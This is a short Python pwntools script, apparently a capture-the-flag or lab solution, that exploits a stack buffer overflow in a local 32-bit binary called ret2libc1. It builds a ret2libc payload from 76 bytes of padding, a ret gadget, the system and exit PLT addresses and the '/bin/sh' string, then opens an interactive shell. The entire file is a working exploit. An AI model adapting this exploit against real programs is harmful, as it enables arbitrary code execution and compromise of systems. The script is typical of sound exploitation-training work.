from pwn import *
import time
from common import plt_address
context.arch = 'i386'
context.log_level = 'info'
elf = ELF('./bin/ret2libc1', checksec=False)
p = process(elf.path, stdin=PTY, stdout=PTY)
rop = ROP(elf)
ret = rop.find_gadget(['ret']).address
shell_path = next(elf.search(b'/bin/sh\0'))
payload = flat(b'A' * 76, ret, plt_address(elf.path, 'system'), plt_address(elf.path, 'exit'), shell_path, 0)
p.recvuntil(b'input:')
p.sendline(payload)
p.recvuntil(b'# ')
p.interactive()










